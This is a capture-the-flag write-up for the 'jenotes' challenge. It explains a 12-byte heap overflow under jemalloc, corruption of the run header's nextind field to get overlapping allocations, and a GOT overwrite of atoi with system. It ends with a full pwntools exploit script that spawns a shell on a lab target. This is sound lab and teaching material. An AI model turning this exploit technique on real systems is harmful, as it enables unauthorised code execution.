# jenotes

## Solution
The challenge uses 32 bit addresses and has partial RELRO. It allows you to allocate up to 40 notes, alongside storing and writing data to those notes.
This challenge also gave source, which is nice. Immediately upon looking into the source code, we can see that it uses `jemalloc`.

```c
void  *je_malloc(size_t);
void   je_free(void *);
#define malloc je_malloc
#define free   je_free
```

We can also see the note struct.
```c
struct note {
    char           name[56];
    char          *data;
    unsigned long  len;
};
```

Investigating further, we can see that the `edit` function has a 12 byte overflow.

```c
static void edit(void)
{
    long i = readidx();
    if (i < 0 || i >= MAXN || !notes[i]) { puts("bad idx"); return; }

    printf("data: ");
    read(0, notes[i]->data, notes[i]->len + 12);
}
```

Additionally, the `add` function allocates 2 chunks of size 64 when adding a note. Note that the size of the `note` struct is 64 bytes, the same as 
`NOTELEN`
```c
    char *buf = malloc(NOTELEN);
    if (!buf) { puts("alloc failed"); return; }

    struct note *n = malloc(sizeof(struct note));
    if (!n) { puts("alloc failed"); return; }
```

With this information, I found some sources on jemalloc, specifically a Phrack article called [Pseudomonarchia jemallocum](https://phrack.org/issues/68/pseudomonarchia-jemallocum)
After reading the article, I understood that jemalloc allocates "runs" for each size of allocation, and each run is typically 0x1000 bytes long. With this challenge, the chunks that are allocated for the notes are both 64 bytes long, thus they both fall into the same run.

See an example of a note below. The first 64 bytes are the data allocation, while the rest is the `note` struct allocation.
```
0xf7c01040:     0x62626262      0x62626262      0x0000000a      0x00000000
0xf7c01050:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c01060:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c01070:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c01080:     0x61616161      0x61616161      0x0000000a      0x00000000
0xf7c01090:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c010a0:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c010b0:     0x00000000      0x00000000      0xf7c01040      0x00000040
```

We can also see that when allocating enough notes, the run is filled, and a new one is allocated. This happens to be between the data and `note` struct allocation for the note 31.

Notice the odd change in the last byte in the address for the last note shown below.
```
0x8058160 <notes+96>:   0xf7c01c80      0xf7c01d00      0xf7c01d80      0xf7c01e00
0x8058170 <notes+112>:  0xf7c01e80      0xf7c01f00      0xf7c01f80      0xf7c02040
```

As we can see, a new run is allocated.
```
0xf7c01fc0:     0x61616161      0x61616161      0x61616161      0x61616161
0xf7c01fd0:     0x61616161      0x61616161      0x61616161      0x61616161
0xf7c01fe0:     0x61616161      0x61616161      0x61616161      0x61616161
0xf7c01ff0:     0x61616161      0x61616161      0x61616161      0x61616161
0xf7c02000:     0x0a09a621      0xffffffff      0x00000008      0xfffffffe
0xf7c02010:     0x7fffffff      0x00000000      0x00000000      0x00000000
0xf7c02020:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c02030:     0x00000000      0x00000000      0x00000000      0x00000000
0xf7c02040:     0x31333133      0x31333133      0x31333133      0x31333133
0xf7c02050:     0x31333133      0x31333133      0x31333133      0x31333133
```
`0xf7c02000` is the start of a new run, specifically it is the `arena_run_s` struct. Also note that `0xf7c02004` is not usually -1, this is just from after most of the solve script is done running. The rest of the struct is untouched.

Section 3.3 of the Phrack article is incredibly useful here, as it notes how the location of the next allocated chunk can be affected by editing the `nextind` part of the struct. To do this, we need to overflow into the struct, which is thankfully possible due to the data allocation being right before the struct.

The Phrack article uses the value of -2 for the overridden value, but that puts the allocation way before the start of the notes allocations. On the other hand, -1 makes the next chunk overlap the 16th note's allocation.
```
0x8058100 <notes>:      0xf7c01080      0xf7c01100      0xf7c01180      0xf7c01200
0x8058110 <notes+16>:   0xf7c01280      0xf7c01300      0xf7c01380      0xf7c01400
0x8058120 <notes+32>:   0xf7c01480      0xf7c01500      0xf7c01580      0xf7c01600
0x8058130 <notes+48>:   0xf7c01680      0xf7c01700      0xf7c01780      0xf7c01800
0x8058140 <notes+64>:   0xf7c01880      0xf7c01900      0xf7c01980      0xf7c01a00
0x8058150 <notes+80>:   0xf7c01a80      0xf7c01b00      0xf7c01b80      0xf7c01c00
0x8058160 <notes+96>:   0xf7c01c80      0xf7c01d00      0xf7c01d80      0xf7c01e00
0x8058170 <notes+112>:  0xf7c01e80      0xf7c01f00      0xf7c01f80      0xf7c02040
0x8058180 <notes+128>:  0xf7c01840
```
Note that the last allocation appears between the 15th and 16th note, when counting from 0. However, since the data allocation is made before the note struct allocation, that means the data allocation is located at 0xf7c01800, which overlaps the 16th note allocation.

With this, we can now override values within the note struct. If we override the data pointer in the struct, we can point it to a GOT entry instead and perform a GOT override to get shell. The way I went about this is by overriding the GOT entry of `atoi` to instead call `system`, then typing `bin/sh` to get a shell.

## Script
Note that `sleep(0.1)` was used a lot because early on `recvuntil` and `sendlineafter` got stuck and I did not want to deal with trying to find out why. 
```py
from pwn import *
from time import sleep

if args.REMOTE:
    p = remote("10.0.2.81", 1341)
else:
    p = process("./jenotes_patched")
libc = ELF("./libc.so.6")

def alloc(idx, name, data):
    sleep(0.1)
    p.sendline(b"1")
    sleep(0.1)
    p.sendline(str(idx).encode())
    sleep(0.1)
    p.send(name)
    sleep(0.1)
    p.sendline(data)
    sleep(0.1)

def edit(idx, data):
    sleep(0.1)
    p.sendline(b"2")
    sleep(0.1)
    p.sendline(str(idx).encode())
    sleep(0.1)
    p.sendline(data)
    sleep(0.1)
def show(idx):
    sleep(0.1)
    p.sendlineafter(b'>', b"3")
    sleep(0.1)
    p.sendlineafter(b'idx', str(idx).encode())
    return p.recvline()
def listall():
    sleep(0.1)
    p.sendlineafter(b'>', b"4")
    sleep(0.1)
    return p.recvline()

def delete(idx):
    sleep(0.1)
    p.sendlineafter(b'>', b"5")
    sleep(0.1)
    p.sendlineafter(b'idx', str(idx).encode())


for i in range(32):
    alloc(i, str(i).encode()*55, b'a'*64)

edit(31, b'a'*64)
show(31)
p.recvuntil(b"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")
p.recvline()
bin_num = p.recvline()

edit(31, b'a'*64 + bin_num + p32(0xffffffff))

alloc(32, b'a', b'a'*56 + p32(0x8058064))
p.sendline(b'a')
show(16)
p.recvuntil(b'?')
p.recvuntil(b'idx')

atoi = p.recvline()[2:6]
atoi = u32(atoi)
print(atoi)
print(hex(libc.symbols["atoi"]))
print(hex(libc.symbols["system"]))
offset = libc.symbols["system"] - libc.symbols["atoi"]

sys = atoi + offset
print(hex(sys))
edit(16, p32(sys))
sleep(0.1)
p.sendline(b"bin/sh")


p.interactive()
```